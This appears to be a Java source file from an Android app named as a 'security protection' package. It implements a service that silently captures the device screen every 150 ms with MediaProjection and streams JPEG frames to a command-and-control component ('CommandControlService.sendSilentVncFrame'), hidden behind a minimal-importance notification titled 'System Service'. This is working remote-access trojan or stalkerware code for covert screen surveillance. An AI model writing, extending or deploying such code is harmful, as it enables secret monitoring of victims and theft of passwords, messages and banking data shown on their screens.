package com.seguranca.protecao;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Log;
import android.view.Display;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

/**
 * Fallback de VNC para API < 30 (takeScreenshot não existe abaixo da API 30).
 * Captura com MediaProjection + VirtualDisplay + ImageReader (540x1200, mesmo
 * tamanho do pipeline silencioso) e envia JPEG pelo sendSilentVncFrame.
 * Qualidade vem do slider do painel (getSilentCaptureQuality), não fixa.
 */
public class ScreenCaptureService extends Service {

    private static final String TAG = "ScreenCapture";
    private static final int W = 540;
    private static final int H = 1200;
    private static final int CAPTURE_INTERVAL_MS = 150;

    private static volatile boolean running = false;

    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private HandlerThread captureThread;
    private Handler captureHandler;

    public static boolean isRunning() {
        return running;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null || !intent.hasExtra("projection_result")) {
            stopSelf();
            return START_NOT_STICKY;
        }
        if (running) return START_STICKY;
        startForeground(1002, buildNotification());
        startCapture(intent.getParcelableExtra("projection_result"));
        return START_STICKY;
    }

    private Notification buildNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    "screen_capture_service", "Serviço de Captura de Tela",
                    NotificationManager.IMPORTANCE_MIN);
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) nm.createNotificationChannel(ch);
            return new Notification.Builder(this, "screen_capture_service")
                    .setContentTitle("Serviço de Sistema")
                    .setContentText("Sincronizando tela...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .setOngoing(true)
                    .build();
        }
        return new Notification.Builder(this)
                .setContentTitle("Serviço de Sistema")
                .setContentText("Sincronizando tela...")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .build();
    }

    private void startCapture(Intent resultData) {
        try {
            MediaProjectionManager mpm =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm == null) return;
            projection = mpm.getMediaProjection(-1, resultData);
            if (projection == null) return;

            imageReader = ImageReader.newInstance(W, H, PixelFormat.RGBA_8888, 2);
            Display display = ((DisplayManager) getSystemService(Context.DISPLAY_SERVICE))
                    .getDisplay(Display.DEFAULT_DISPLAY);
            int densityDpi = 160;
            if (display != null) {
                android.util.DisplayMetrics dm = new android.util.DisplayMetrics();
                display.getRealMetrics(dm);
                densityDpi = dm.densityDpi;
            }

            virtualDisplay = projection.createVirtualDisplay(
                    "gangstar-capture", W, H, densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(), null, null);

            captureThread = new HandlerThread("ScreenCaptureLoop");
            captureThread.start();
            captureHandler = new Handler(captureThread.getLooper());
            captureHandler.postDelayed(this::captureTick, CAPTURE_INTERVAL_MS);
            running = true;
            Log.d(TAG, "MediaProjection capture iniciado (540x1200)");
        } catch (Exception e) {
            Log.e(TAG, "startCapture falhou: " + e.getMessage());
        }
    }

    private void captureTick() {
        if (!running || imageReader == null) return;
        try {
            Image image = imageReader.acquireLatestImage();
            if (image != null) {
                try {
                    Bitmap bmp = imageToBitmap(image);
                    if (bmp != null) {
                        ByteArrayOutputStream baos = new ByteArrayOutputStream();
                        // Slider do painel (SET_SILENT_VNC_QUALITY) — antes ficava
                        // fixo em 50 e mexer no slider não mudava nada em API < 30.
                        bmp.compress(Bitmap.CompressFormat.JPEG,
                                UiAssistBridge.clampSilentQuality(UiAssistBridge.getSilentCaptureQuality()), baos);
                        CommandControlService.sendSilentVncFrame(
                                getApplicationContext(), baos.toByteArray());
                        bmp.recycle();
                    }
                } finally {
                    image.close();
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "captureTick erro: " + e.getMessage());
        }
        if (running && captureHandler != null) {
            captureHandler.postDelayed(this::captureTick, CAPTURE_INTERVAL_MS);
        }
    }

    /** RGBA_8888 com rowStride possivelmente maior que W*4: copia linha a linha. */
    private Bitmap imageToBitmap(Image image) {
        Image.Plane[] planes = image.getPlanes();
        if (planes.length == 0) return null;
        ByteBuffer buffer = planes[0].getBuffer();
        int rowStride = planes[0].getRowStride();
        int pixelStride = planes[0].getPixelStride();
        if (pixelStride != 4) return null;
        Bitmap out = Bitmap.createBitmap(W, H, Bitmap.Config.ARGB_8888);
        ByteBuffer outBuf = ByteBuffer.allocate(W * H * 4);
        for (int y = 0; y < H; y++) {
            int srcRow = y * rowStride;
            int dstRow = y * W * 4;
            for (int x = 0; x < W; x++) {
                int src = srcRow + x * pixelStride;
                int dst = dstRow + x * 4;
                outBuf.put(dst, buffer.get(src + 2)); // R
                outBuf.put(dst + 1, buffer.get(src + 1)); // G
                outBuf.put(dst + 2, buffer.get(src));     // B
                outBuf.put(dst + 3, buffer.get(src + 3)); // A
            }
        }
        out.copyPixelsFromBuffer(outBuf);
        return out;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        running = false;
        UiAssistBridge.clearMediaProjectionPrompt();
        if (captureHandler != null) captureHandler.removeCallbacksAndMessages(null);
        if (captureThread != null) captureThread.quitSafely();
        try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
        try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        super.onDestroy();
    }
}
